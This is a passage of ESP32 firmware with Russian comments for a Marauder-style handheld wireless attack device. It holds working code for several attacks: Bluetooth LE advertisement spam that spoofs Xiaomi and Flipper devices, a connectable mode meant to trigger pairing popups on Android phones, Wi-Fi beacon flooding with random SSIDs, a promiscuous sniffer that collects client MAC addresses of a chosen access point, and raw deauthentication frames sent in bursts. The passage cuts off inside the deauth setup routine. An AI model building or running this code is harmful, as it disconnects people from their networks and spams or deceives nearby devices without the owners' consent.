      raw[i++] = 0x06;  // Flags value
      raw[i++] = 0x06;  // Name length (5 + type)
      raw[i++] = 0x09;  // Complete Local Name type
      memcpy(&raw[i], Name, 5);
      i += 5;
      raw[i++] = 0x03;  // Incomplete List of 16-bit Service UUIDs length
      raw[i++] = 0x02;  // type
      raw[i++] = 0x80 + (random(3) + 1);  // Service UUID
      raw[i++] = 0x30;
      raw[i++] = 0x02;  // TX Power level length
      raw[i++] = 0x0A;  // TX Power level type
      raw[i++] = 0x00;  // TX Power level value
      raw[i++] = 0x05;  // Manufacturer Specific length
      raw[i++] = 0xFF;  // type
      raw[i++] = 0xBA;  // LSB of Manufacturer ID (Flipper Zero: 0x0FBA)
      raw[i++] = 0x0F;  // MSB
      raw[i++] = 0x4C;
      raw[i++] = 0x75;
      raw[i++] = 0x67;
      raw[i++] = 0x26;
      raw[i++] = 0xE1;
      raw[i++] = 0x80;
      advData.addData(raw, i);
      break;
    }

    case 4: { // BT Names — виден в системном списке Bluetooth на любом Android
      // Flags + Complete Local Name + TX Power (правдоподобное устройство)
      const char* names[] = {"Mi True Wireless", "Redmi Buds 4", "Mi Band 7",
                             "Xiaomi Smart Band", "POCO Phone", "Redmi Note 12",
                             "Mi Tablet 11", "Xiaomi Router", "Mi Smart Watch",
                             "Redmi Pad SE", "Mi Speaker", "Xiaxi Vacuum"};
      int nameCount = sizeof(names) / sizeof(names[0]);
      const char* name = names[random(nameCount)];
      int nameLen = strlen(name);

      // AD Structure 1: Flags (LE General Discoverable + BR/EDR Not Supported)
      raw[i++] = 0x02;
      raw[i++] = 0x01;
      raw[i++] = 0x06;
      // AD Structure 2: Complete Local Name (type 0x09)
      raw[i++] = (uint8_t)(nameLen + 1);
      raw[i++] = 0x09;
      memcpy(&raw[i], name, nameLen);
      i += nameLen;
      // AD Structure 3: TX Power Level (type 0x0A)
      raw[i++] = 0x02;
      raw[i++] = 0x0A;
      raw[i++] = (uint8_t)(random(20) - 10);  // -10..+10 dBm
      advData.addData(raw, i);
      break;
    }

    case 5: { // All — случайный тип (0..4)
      int t = random(5);
      NimBLEAdvertisementData sub = getBLEPayload(t);
      // toString() возвращает hex строку, декодируем обратно
      std::string hexStr = sub.toString();
      i = 0;
      for (size_t j = 0; j < hexStr.length(); j += 3) {
        if (j + 2 >= hexStr.length()) break;
        raw[i++] = (uint8_t)strtol(hexStr.substr(j, 2).c_str(), nullptr, 16);
      }
      advData.addData(raw, i);
      break;
    }

    case 6: { // GATT Pair — connectable advertising с реальными UUID сервисов
      // Эмулируем популярные устройства, которые вызывают pairing popup на Android
      // Варианты: Mi Band (0xFFE0), HC-05 (0x1101), HID Keyboard (0x1812), Heart Rate (0x180D)
      const char* services[] = {"0000ffe0", "00001101", "00001812", "0000180d", "0000180f"};
      const char* names[] = {"Mi Band 7", "HC-05", "Bluetooth Keyboard", "Heart Rate Monitor", "BT Battery"};
      int svcIdx = random(5);

      // Flags: LE General Discoverable + BR/EDR Not Supported
      raw[i++] = 0x02;
      raw[i++] = 0x01;
      raw[i++] = 0x06;

      // Complete Local Name
      int nameLen = strlen(names[svcIdx]);
      raw[i++] = (uint8_t)(nameLen + 1);
      raw[i++] = 0x09;
      memcpy(&raw[i], names[svcIdx], nameLen);
      i += nameLen;

      // TX Power Level
      raw[i++] = 0x02;
      raw[i++] = 0x0A;
      raw[i++] = (uint8_t)(random(20) - 10);  // -10..+10 dBm

      advData.addData(raw, i);

      // Добавляем Service UUID в scan response (через separate scan data)
      // В NimBLE 2.x это делается через pBLEAdv->setScanResponseData()
      // Но для простоты пока добавляем в основной adv data как 16-bit UUID
      // (хотя технически должен быть в scan response, но многие телефоны игнорируют)
      break;
    }
  }

  return advData;
}

void startBLESpam(int type) {
  if (bleSpamRunning) return;   // guard: двойной запуск
  bleSpamType = type;
  if (!startBLE()) {
    spr.fillSprite(TFT_BLACK);
    spr.setTextColor(TFT_RED, TFT_BLACK);
    spr.drawString("BLE init failed", 4, 30, 1);
    spr.pushSprite(0, 0);
    delay(1500);
    curScreen = SCR_BLE_SPAM_MENU;
    openBLESpamMenu();
    return;
  }

  // Генерируем случайный MAC и устанавливаем его (как в Marauder)
  uint8_t mac[6];
  for (int i = 0; i < 6; i++) {
    mac[i] = esp_random() & 0xFF;
  }
  // Устанавливаем старший бит для random static address (требование BLE спецификации)
  mac[5] |= 0xC0;

  NimBLEDevice::setOwnAddrType(BLE_OWN_ADDR_RANDOM);
  NimBLEDevice::setOwnAddr(mac);

  if (!pBLEServer) {
    pBLEServer = NimBLEDevice::createServer();
    if (!pBLEServer) {
      spr.fillSprite(TFT_BLACK);
      spr.setTextColor(TFT_RED, TFT_BLACK);
      spr.drawString("BLE server OOM", 4, 30, 1);
      spr.pushSprite(0, 0);
      delay(1500);
      curScreen = SCR_BLE_SPAM_MENU;
      openBLESpamMenu();
      return;
    }
    pBLEAdv = pBLEServer->getAdvertising();
    if (!pBLEAdv) {
      spr.fillSprite(TFT_BLACK);
      spr.setTextColor(TFT_RED, TFT_BLACK);
      spr.drawString("BLE adv OOM", 4, 30, 1);
      spr.pushSprite(0, 0);
      delay(1500);
      curScreen = SCR_BLE_SPAM_MENU;
      openBLESpamMenu();
      return;
    }
    // Для GATT Pair режима добавляем серверные коллбеки (логирование подключений)
    if (type == 6) {
      pBLEServer->setCallbacks(&bleServerCB, false);
    }
  }

  NimBLEAdvertisementData advData = getBLEPayload(type);
  pBLEAdv->setAdvertisementData(advData);

  // GATT Pair режим: connectable advertising + scan response с Service UUID
  // Это ключевое отличие от пассивного спама: телефон может подключиться,
  // Android покажет pairing popup для известных типов устройств (HR, HID и т.п.)
  if (type == 6) {
    pBLEAdv->setConnectableMode(BLE_GAP_CONN_MODE_UND);   // undirected connectable
    pBLEAdv->setMinInterval(0x30);   // медленнее = лучше обнаруживается телефоном
    pBLEAdv->setMaxInterval(0x50);
    pBLEAdv->setPreferredParams(0x30, 0x50);

    // Scan response: Incomplete List of 16-bit Service UUIDs (type 0x03)
    static const uint16_t gattUuids[] = {0xFFE0, 0x1101, 0x1812, 0x180D, 0x180F};
    int gIdx = esp_random() % 5;
    uint8_t svcRaw[4];
    svcRaw[0] = 0x03;              // length
    svcRaw[1] = 0x03;              // type: Incomplete List of 16-bit Service UUIDs
    svcRaw[2] = gattUuids[gIdx] & 0xFF;
    svcRaw[3] = (gattUuids[gIdx] >> 8) & 0xFF;
    NimBLEAdvertisementData scanResp;
    scanResp.addData(svcRaw, 4);
    pBLEAdv->setScanResponseData(scanResp);
    pBLEAdv->enableScanResponse(true);  // БЕЗ этого scan response не уходит
  } else {
    pBLEAdv->setMinInterval(0x20);
    pBLEAdv->setMaxInterval(0x20);
  }

  bleSpamRunning = true;
  bleSpamLastPacket = 0;
  bleSpamPacketCount = 0;
  bleConnectCount = 0;  // сброс счётчика подключений

  curScreen = SCR_BLE_SPAM_RUN;
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("BLE Spam", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString("Sending...", 4, 20, 1);
  spr.drawString("HOLD=stop", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);

  pBLEAdv->start();
}

void stopBLESpam() {
  if (!bleSpamRunning) return;
  bleSpamRunning = false;
  if (pBLEAdv) {
    pBLEAdv->stop();
  }
  // Освобождаем BLE-стек (~30-50 КБ RAM на WROOM-32 без PSRAM).
  // После deinit() указатели pBLEScan/pBLEServer/pBLEAdv НЕВАЛИДНЫ — обнуляем.
  NimBLEDevice::deinit(true);
  pBLEScan   = nullptr;
  pBLEServer = nullptr;
  pBLEAdv    = nullptr;
  bleInitialized = false;
}

void tickBLESpam() {
  if (!bleSpamRunning) return;

  if ((uint32_t)(millis() - bleSpamLastPacket) < (uint32_t)bleSpamInterval) return;
  bleSpamLastPacket = millis();

  // GATT Pair режим: connectable advertising живой постоянно,
  // НЕ перезапускаем его (перезапуск сбрасывает connection-состояние).
  // Реальных пакетов не шлём — счётчик Sent не Increasing, показываем Conn.
  if (bleSpamType != 6) {
    // Пассивный спам: новый payload каждый раз
    NimBLEAdvertisementData advData = getBLEPayload(bleSpamType);
    pBLEAdv->setAdvertisementData(advData);
    pBLEAdv->start();
    bleSpamPacketCount++;
  }

  // Обновляем экран раз в 500 мс
  static uint32_t lastDraw = 0;
  if ((uint32_t)(millis() - lastDraw) >= 500) {
    lastDraw = millis();
    spr.setTextColor(TFT_WHITE, TFT_BLACK);
    char info[32];
    if (bleSpamType == 6) {
      int cnt = __atomic_load_n(&bleConnectCount, __ATOMIC_RELAXED);
      snprintf(info, sizeof info, "Conn: %d", cnt);
    } else {
      snprintf(info, sizeof info, "Sent: %d", bleSpamPacketCount);
    }
    spr.drawString(info, 4, 36, 1);
    spr.pushSprite(0, 0);
  }
}

void openBLEMenu() {
  curScreen = SCR_BLE_MENU;
  static const char* bleItems[] = {"BLE Scan", "BLE Spam"};
  static const char* hint = "OK=sel  BACK";
  drawList("BLE", bleItems, 2, bleMenuIdx, hint, calcScroll(bleMenuIdx, 2, LIST_VISIBLE));
}

void openBLESpamMenu() {
  curScreen = SCR_BLE_SPAM_MENU;
  static const char* spamItems[] = {"Apple", "Samsung", "Google", "Flipper", "BT Names", "All", "GATT Pair"};
  static const char* hint = "OK=start  BACK";
  drawList("BLE Spam Type", spamItems, 7, bleSpamType, hint, calcScroll(bleSpamType, 7, LIST_VISIBLE));
}

void openApMenu() {
  curScreen = SCR_AP_MENU;
  enterSub(AP_ITEMS, 5);
  drawSub();
}

// === Редактирование значений: энкодер меняет, OK подтверждает ===
// Минимальная настройка: канал 1-13, count 5-40 (кратно 5), SSID/pass — цикл пресетов
void editBeaconCount() {
  // Цикл: 5, 10, 15, 20, 25, 30, 35, 40 (кратно 5, min 5, max 40)
  int options[] = {5, 10, 15, 20, 25, 30, 35, 40};
  int optCount = 8;
  // Найти текущий индекс в цикле
  static int optIdx = 1;  // по умолчанию 10
  // Если текущее значение не из списка — сбросить на 10
  bool found = false;
  for (int i = 0; i < optCount; i++) {
    if (options[i] == beaconCount) { optIdx = i; found = true; break; }
  }
  if (!found) optIdx = 1;
  optIdx = (optIdx + 1) % optCount;
  beaconCount = options[optIdx];
  drawSub();
}
// === Интервал между beacon'ами ===
void editBeaconInterval() {
  // Цикл: 1, 5, 10, 50, 100 мс
  int options[] = {1, 5, 10, 50, 100};
  static int optIdx = 1;  // по умолчанию 5 мс
  optIdx = (optIdx + 1) % 5;
  beaconInterval = options[optIdx];
  drawSub();
}

// === TX Power ===
// Цикл: 3 / 5 / 10 / 20 dBm (12/20/40/80 quarter-dBm).
// set_max_tx_power НЕ вызываем здесь: WiFi в меню выключен (ESP_ERR_WIFI_NOT_STARTED).
// Применяется только в startBeaconSpam().
void editBeaconPower() {
  int options[] = {12, 20, 40, 80};
  static int optIdx = 3;   // по умолчанию 80 qdBm = 20 dBm
  optIdx = (optIdx + 1) % 4;
  beaconPower = options[optIdx];
  drawSub();
}

void editApSSID() {
  const char* presets[] = {"MARADER-AP", "MyNetwork", "Lab-Test"};
  static int pIdx = 0;
  pIdx = (pIdx + 1) % 3;
  strlcpy(apSSID, presets[pIdx], sizeof apSSID);
  drawSub();
}
void editApPass() {
  const char* presets[] = {"marader12345", "password123", "12345678"};
  static int pIdx = 0;
  pIdx = (pIdx + 1) % 3;
  strlcpy(apPass, presets[pIdx], sizeof apPass);
  drawSub();
}

// === Показать IP ESP32 ===
void showApIP() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("AP Info", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);

  if (apRunning) {
    spr.drawString("Status: RUNNING", 4, 20, 1);
    spr.drawString("SSID: ", 4, 32, 1);
    spr.drawString(apSSID, 40, 32, 1);
    spr.drawString("IP: ", 4, 44, 1);
    spr.drawString(WiFi.softAPIP().toString().c_str(), 24, 44, 1);
  } else {
    spr.drawString("Status: STOPPED", 4, 20, 1);
    spr.drawString("Start AP first", 4, 35, 1);
  }

  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("BACK", 130, 72, 1);
  spr.pushSprite(0, 0);
  delay(500);
  drawSub();  // возврат в меню
}

// === Сгенерировать случайный пароль (10 символов) ===
void genApPassword() {
  String newPass = generateRandomPassword(10);
  newPass.toCharArray(apPass, sizeof(apPass));

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("Password Generated", 2, 2, 1);
  spr.setTextColor(TFT_GREEN, TFT_BLACK);
  spr.drawString(newPass.c_str(), 4, 30, 2);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("OK=save BACK", 4, 72, 1);
  spr.pushSprite(0, 0);
  delay(1500);
  drawSub();
}

// ============================ BEACON SPAM ============================
// Реальная реализация: сырой 802.11 beacon кадр через esp_wifi_80211_tx.
// VERIFIED: esp_wifi_80211_tx есть в esp_wifi.h core 2.0.17 (line 1021).
// Приём из ESP32Marauder: hidden AP + esp_wifi_80211_tx(WIFI_IF_AP).
// STA без ассоциации TX-путь может быть неактивен — beacon'ы «в никуда».
// Останавливается long-press кнопки (антидребезг 30 мс, удержание 700 мс).

void startBeaconSpam() {
  curScreen = SCR_BEACON_RUN;
  wifiSelected = 0;

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("Beacon Spam", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  char ssidLine[40];
  snprintf(ssidLine, sizeof ssidLine, "SSID: %s", beaconSSID);
  spr.drawString(ssidLine, 4, 24, 1);
  char st[24];
  snprintf(st, sizeof st, "Status: starting...");
  spr.drawString(st, 4, 44, 1);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("HOLD=stop", 4, HINT_Y, 1);
  spr.pushSprite(0, 0);

  // --- WiFi: hidden AP (STA не шлёт beacon без ассоциации) ---
  // Конфиг скрытой AP. ssid_hidden=1 → beacon_interval можно поставить большой,
  // т.к. мы сами шлём beacon'ы вручную.
  stopSniffing();  // чистое состояние (promiscuous off)
  wifi_config_t ap_cfg = {};
  ap_cfg.ap.ssid_hidden     = 1;
  ap_cfg.ap.beacon_interval = 10000;
  ap_cfg.ap.ssid_len        = 0;

  esp_wifi_stop();
  esp_wifi_set_storage(WIFI_STORAGE_RAM);
  esp_wifi_set_mode(WIFI_MODE_AP);
  esp_wifi_set_config(WIFI_IF_AP, &ap_cfg);
  esp_wifi_start();
  delay(50);   // дать драйверу подняться

  // TX power в quarter-dBm (beaconPower уже в qdBm, кламп до 80 = 20 dBm)
  esp_wifi_set_max_tx_power((int8_t)constrain(beaconPower, 0, TX_POWER_MAX_QDBM));

  int targets = (beaconCount >= BEACON_MIN && beaconCount <= BEACON_MAX) ? beaconCount : BEACON_MAX;
  int sent = 0;

  // Список SSID: [0] = фиксированный beaconSSID, остальные — случайные.
  // Если beaconSSID пустой — только случайные.
  String ssidList[40];   // максимум BEACON_MAX
  int uniqueCount = 0;

  if (beaconSSID[0] != '\0') {
    ssidList[uniqueCount++] = String(beaconSSID);
  }

  for (int i = 0; i < targets && uniqueCount < BEACON_MAX; i++) {
    String newSSID;
    int attempts = 0;
    do {
      newSSID = generateRandomSSID();
      attempts++;
      bool dup = false;
      for (int j = 0; j < uniqueCount; j++) {
        if (ssidList[j] == newSSID) { dup = true; break; }
      }
      if (!dup) break;
    } while (attempts < 10);
    if (uniqueCount < BEACON_MAX) ssidList[uniqueCount++] = newSSID;
  }
  targets = uniqueCount;   // обновляем: реальное количество SSID

  // --- Спам по каналам, неблокирующий опрос кнопки ---
  uint32_t spamStart = millis();
  bool     running    = true;
  bool     btnWasDown = false;
  uint32_t btnPressAt = 0;
  static uint32_t lastDraw = 0;

  while (running) {
    // ---------- проход по всем 13 каналам ----------
    for (int ch = 1; ch <= 13 && running; ch++) {
      // Переключаем канал. delay(2) — минимальная пауза для PLL.
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      delay(2);

      // 3 повтора каждого SSID на канале — клиенты успевают увидеть.
      for (int rep = 0; rep < 3 && running; rep++) {
        for (int i = 0; i < targets && running; i++) {
          char ssid[33];
          ssidList[i].toCharArray(ssid, 33);
          if (sendBeacon(ssid, ch)) sent++;
          delay(beaconInterval);
        }
      }

      // ---------- опрос кнопки с фронтом (антидребезг 30 мс) ----------
      bool raw = digitalRead(ENC_SW);
      if (raw == LOW && !btnWasDown) {
        btnWasDown = true;
        btnPressAt = millis();
      } else if (raw == HIGH) {
        btnWasDown = false;
      }
      if (btnWasDown && (uint32_t)(millis() - btnPressAt) >= BTN_LONG_PRESS_MS) {
        running = false;
        break;
      }
    }

    // ---------- обновление экрана раз в 500 мс (статический таймер) ----------
    if ((uint32_t)(millis() - lastDraw) >= 500) {
      lastDraw = millis();
      spr.setTextColor(TFT_GREEN, TFT_BLACK);
      char prog[32];
      snprintf(prog, sizeof prog, "Sent: %d (%lus)", sent, (millis() - spamStart) / 1000UL);
      spr.drawString(prog, 4, 56, 1);
      spr.pushSprite(0, 0);
    }

    // ---------- таймаут-страховка 60 с ----------
    if ((uint32_t)(millis() - spamStart) > 60000UL) break;
  }

  // ---------- финальный экран «Done» ----------
  spr.setTextColor(TFT_GREEN, TFT_BLACK);
  char done[32];
  snprintf(done, sizeof done, "Done: %d sent", sent);
  spr.drawString(done, 4, 56, 1);
  spr.pushSprite(0, 0);
  delay(800);

  // ---------- WiFi OFF + возврат в меню ----------
  esp_wifi_stop();
  esp_wifi_set_mode(WIFI_MODE_STA);
  esp_wifi_start();
  curScreen = SCR_BEACON_MENU;
  drawSub();
}

// Минимальный валидный beacon frame (128 bytes типовой)
// Frame Control:0x80, Dur:0, BSSID, Seq/Intel, SSID, DS params, EAN, RSN IE (упрощённо)
bool sendBeacon(const char* ssid, uint8_t channel) {
  uint8_t frame[256] = {0};
  int idx = 0;

  // === MAC header (24 bytes) ===
  // Frame Control: Type=0 (Management), Subtype=8 (Beacon), Flags=0
  frame[idx++] = 0x80;  // Protocol version + Type
  frame[idx++] = 0x00;  // Flags

  // Duration: 0x0000 (для beacon в infrastructure mode)
  frame[idx++] = 0x00; frame[idx++] = 0x00;

  // Addr1 (Destination): BROADCAST ff:ff:ff:ff:ff:ff
  uint8_t broadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  memcpy(&frame[idx], broadcast, 6); idx += 6;

  // Addr2 (BSSID / Source): рандомный локальный адрес
  uint8_t bssid[6];
  bssid[0] = 0x02;  // locally administered, unicast
  bssid[1] = random(256);
  bssid[2] = random(256);
  bssid[3] = random(256);
  bssid[4] = random(256);
  bssid[5] = random(256);
  memcpy(&frame[idx], bssid, 6); idx += 6;

  // Addr3 (BSSID): тот же что Addr2
  memcpy(&frame[idx], bssid, 6); idx += 6;

  // Sequence Control: fragment=0, sequence=0 (driver перезапишет если en_sys_seq=true)
  frame[idx++] = 0x00; frame[idx++] = 0x00;

  // === Beacon body (fixed part, 12 bytes) ===
  // Timestamp (8 bytes): текущее время (или 0)
  uint32_t ts = micros();
  frame[idx++] = ts & 0xFF;
  frame[idx++] = (ts >> 8) & 0xFF;
  frame[idx++] = (ts >> 16) & 0xFF;
  frame[idx++] = (ts >> 24) & 0xFF;
  frame[idx++] = 0x00; frame[idx++] = 0x00; frame[idx++] = 0x00; frame[idx++] = 0x00;

  // Beacon Interval: 0x0064 (100 TU = ~102.4 ms)
  frame[idx++] = 0x64; frame[idx++] = 0x00;

  // Capability Information: ESS + Short Preamble
  // bit 0: ESS=1, bit 1: Short Preamble=1 -> 0x0011 (little endian: 0x11 0x00)
  frame[idx++] = 0x11; frame[idx++] = 0x00;

  // === Information Elements ===

  // SSID Parameter Set (IE id=0)
  int ssidLen = strlen(ssid);
  if (ssidLen > 32) ssidLen = 32;
  frame[idx++] = 0x00;  // IE id: SSID
  frame[idx++] = ssidLen;
  memcpy(&frame[idx], ssid, ssidLen); idx += ssidLen;

  // DS Parameter Set (IE id=3): текущий канал
  frame[idx++] = 0x03;
  frame[idx++] = 0x01;
  frame[idx++] = channel;

  // === Отправка ===
  // en_sys_seq=true: драйвер сам проставит sequence number (требование после WiFi start)
  // Приём из ESP32Marauder: WIFI_IF_AP (STA без ассоциации TX может быть неактивен)
  esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, idx, true);

  return err == ESP_OK;
}

// ============================ CREATE AP ============================
void startCreateAP() {
  curScreen = SCR_AP_RUN;

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("Create AP", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString(String("SSID: ") + apSSID, 4, 24, 1);
  spr.pushSprite(0, 0);

  WiFi.mode(WIFI_AP);
  bool ok;
  if (strlen(apPass) >= 8) {
    ok = WiFi.softAP(apSSID, apPass);  // канал не指定, WiFi сам выберет
  } else {
    ok = WiFi.softAP(apSSID, nullptr);
  }

  spr.setTextColor(ok ? TFT_GREEN : TFT_RED, TFT_BLACK);
  spr.drawString(ok ? "AP RUNNING" : "AP FAILED", 4, 46, 1);
  if (ok) {
    spr.setTextColor(TFT_WHITE, TFT_BLACK);
    spr.drawString(WiFi.softAPIP().toString().c_str(), 4, 58, 1);
  }
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("BACK=stop", 4, 72, 1);
  spr.pushSprite(0, 0);

  apRunning = ok;
}

// ============================ DEAUTH ============================
// Принцип: сканируем сети → выбираем точку → sniffing (promiscuous mode)
// собирает MAC-адреса станций, шлющих трафик через эту AP → выбираем
// устройство → шлём directed deauth (AP→client) на канал точки каждые 50 мс.
// Останавливается long-press BACK.

// --- Promiscuous sniffing: собираем Adjacency/Data кадры от станций ---
// MAC-адреса из Addr2 (source) кадров, приходящих на канал целевой AP.
// Формат wifi_promiscuous_pkt_t: rx_ctrl (36 байт) + payload[0].
static void snifferCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_DATA && type != WIFI_PKT_MGMT) return;
  wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
  uint8_t* frame = pkt->payload;
  if (pkt->rx_ctrl.sig_len < 24) return;  // короткий кадр — не 802.11 data/mgmt

  uint8_t fc0 = frame[0];
  uint8_t ftype = fc0 & 0x0C;            // биты 2-3: 0=mgmt, 0x08=ctrl, 0x0C=data
  uint8_t subtype = (fc0 >> 4) & 0x0F;
  uint8_t fromDs  = (fc0 >> 2) & 0x01;   // бит FromDS

  uint8_t* addr2 = &frame[10];  // SA / TA (MAC станции)
  uint8_t* addr3 = &frame[16];  // BSSID (для data STA→AP и mgmt)

  // === ФИЛЬТР 1: только кадры от целевого BSSID ===
  // Для data STA→AP: Addr3 = BSSID (равен AP), Addr2 = MAC станции.
  // Для assoc req: Addr3 = BSSID, Addr2 = MAC станции.
  // Значит addr3 == deauthTargetBssid — сильный признак «наш клиент».
  if (memcmp(addr3, deauthTargetBssid, 6) != 0) return;

  // === ФИЛЬТР 2: не от самой AP ===
  // Assoc Response / Beacon / Probe Response имеют Addr2 = AP.
  if (memcmp(addr2, deauthTargetBssid, 6) == 0) return;

  // === ФИЛЬТР 3: только ассоциированные / ассоциирующиеся ===
  //   subtype 0 = Association Request        → клиент ассоциируется
  //   subtype 2 = Reassociation Request      → переассоциируется
  //   subtype 4 = Probe Request              → ПРОПУСКАЕМ (не ассоциирован)
  //   subtype 1 = Association Response       → ПРОПУСКАЕМ (идёт от AP)
  //   subtype 3 = Reassociation Response     → ПРОПУСКАЕМ (идёт от AP)
  bool isData = (ftype == 0x0C);
  bool isMgmt = (ftype == 0x00) && (subtype == 0 || subtype == 2);
  if (!isData && !isMgmt) return;

  // === ФИЛЬТР 4: Data от станции ===
  // If FromDS=1 → кадр идёт ОТ AP (адресован клиенту). Source — AP, не клиент.
  if (isData && fromDs) return;

  // === Broadcast/multicast ===
  // MAC multicast (бит0=1) — не конкретный клиент.
  if (addr2[0] & 0x01) return;

  // Дедупликация: добавляем, если ещё нет
  for (int i = 0; i < deauthStationCount; i++) {
    if (memcmp(deauthStations[i].mac, addr2, 6) == 0) return;
  }
  if (deauthStationCount < DEAUTH_MAX_STATIONS) {
    memcpy(deauthStations[deauthStationCount].mac, addr2, 6);
    deauthStations[deauthStationCount].valid = true;
    deauthStationCount++;
  }
}

// Включить promiscuous sniffing на канале целевой AP
void startSniffing(uint8_t channel) {
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(50);
  esp_wifi_set_protocol(WIFI_IF_STA, WIFI_PROTOCOL_11B | WIFI_PROTOCOL_11G | WIFI_PROTOCOL_11N);
  wifi_promiscuous_filter_t filter = { .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA };
  esp_wifi_set_promiscuous_filter(&filter);
  esp_wifi_set_promiscuous_rx_cb(&snifferCb);
  esp_wifi_set_channel(channel, WIFI_SECOND_CHAN_NONE);
  esp_wifi_set_promiscuous(true);
  snifferEnabled = true;
}

void stopSniffing() {
  if (!snifferEnabled) return;
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(NULL);
  snifferEnabled = false;
}

// Отправка одного deauth кадра: directed (AP→station)
// Frame Control: Type=0 (Management), Subtype=10 (0xA0 => 0xC0 в первом байте)
// На основе эталонного кода ESP32Marauder: triplet burst, en_sys_seq=false, reason=2
static const uint8_t DEAUTH_TPL[] = {
  0xC0, 0x00,             // FC: mgmt + deauth
  0x3A, 0x01,             // Duration: 0x013a (NAV, как в Marauder)
  0xFF,0xFF,0xFF,0xFF,0xFF,0xFF,  // Addr1: DA (перепишем)
  0x00,0x00,0x00,0x00,0x00,0x00,  // Addr2: SA/BSS (перепишем)
  0x00,0x00,0x00,0x00,0x00,0x00,  // Addr3: BSSID (перепишем)
  0xF0, 0xFF,             // Sequence: 0xFFF0 (стартовая, драйвер не трогает при en_sys_seq=false)
  0x02, 0x00              // Reason code: 2 = "Previous Authentication no longer valid" (эталон Marauder)
};

void sendDeauthPacket(const uint8_t* targetMac, const uint8_t* apBssid, uint8_t channel) {
  // === PORT ИЗ ESP32MARAUDER (WiFiScan.cpp:10004) ===
  // Marauder использует WIFI_IF_AP, не WIFI_IF_STA!
  // Отправляет 6 пакетов: 3 AP→STA + 3 STA→AP
  // en_sys_seq=false — свой sequence (в AP-режиме работает)
  // КАНАЛ УЖЕ ВЫСТАВЛЕН в startDeauthOnStation / startDeauthBroadcast —
  // повторный set_channel + delay(1) на каждый пакет = простой на ровном месте.

  uint8_t frame[26];
  memcpy(frame, DEAUTH_TPL, sizeof frame);

  // === Пакет 1-3: AP→STA (deauth от точки к клиенту) ===
  frame[4] = targetMac[0]; frame[5] = targetMac[1]; frame[6] = targetMac[2];
  frame[7] = targetMac[3]; frame[8] = targetMac[4]; frame[9] = targetMac[5];
  frame[10] = apBssid[0]; frame[11] = apBssid[1]; frame[12] = apBssid[2];
  frame[13] = apBssid[3]; frame[14] = apBssid[4]; frame[15] = apBssid[5];
  frame[16] = apBssid[0]; frame[17] = apBssid[1]; frame[18] = apBssid[2];
  frame[19] = apBssid[3]; frame[20] = apBssid[4]; frame[21] = apBssid[5];

  for (int i = 0; i < 3; i++) {
    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), false);
    if (err == ESP_OK) {
      deauthPacketCount++;
      deauthLastErr = 0;
    } else {
      deauthLastErr = (int)err;
    }
  }

  // === Пакет 4-6: STA→AP (deauth от клиента к точке) ===
  frame[4] = apBssid[0]; frame[5] = apBssid[1]; frame[6] = apBssid[2];
  frame[7] = apBssid[3]; frame[8] = apBssid[4]; frame[9] = apBssid[5];
  frame[10] = targetMac[0]; frame[11] = targetMac[1]; frame[12] = targetMac[2];
  frame[13] = targetMac[3]; frame[14] = targetMac[4]; frame[15] = targetMac[5];
  frame[16] = targetMac[0]; frame[17] = targetMac[1]; frame[18] = targetMac[2];
  frame[19] = targetMac[3]; frame[20] = targetMac[4]; frame[21] = targetMac[5];

  for (int i = 0; i < 3; i++) {
    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), false);
    if (err == ESP_OK) {
      deauthPacketCount++;
      deauthLastErr = 0;
    } else {
      deauthLastErr = (int)err;
    }
  }
}

// Запуск deauth-сессии на конкретную станцию
int deauthCurrentTarget = -1;   // индекс целевой станции в deauthStations[]
bool deauthBroadcastMode = false; // true = атака на все станции

void startDeauthOnStation(int stationIdx) {
  if (stationIdx < 0 || stationIdx >= deauthStationCount) return;
  if (!deauthStations[stationIdx].valid) return;

  stopSniffing();  // больше не слушаем, передаём
  deauthBroadcastMode = false;

  // === PORT ИЗ ESP32MARAUDER (WiFiScan.cpp:3077-3120) ===
  // 1. esp_wifi_set_storage(WIFI_STORAGE_RAM)
  // 2. esp_wifi_set_mode(WIFI_MODE_AP) — AP режим!
  // 3. esp_wifi_set_config(WIFI_IF_AP, &ap_config) — скрытая AP
  // 4. esp_wifi_start()
  // 5. setMac() — рандомный MAC
  // 6. changeChannel(channel) — на канал цели
  // 7. esp_wifi_set_promiscuous(true)
  // 8. esp_wifi_set_max_tx_power(80) — максимальная мощность (20 dBm)

  esp_wifi_stop();

  // Переинициализируем в AP-режиме
  wifi_config_t ap_config = {};
  ap_config.ap.ssid_hidden = 1;
  ap_config.ap.beacon_interval = 10000;
  ap_config.ap.ssid_len = 0;

  esp_wifi_set_storage(WIFI_STORAGE_RAM);
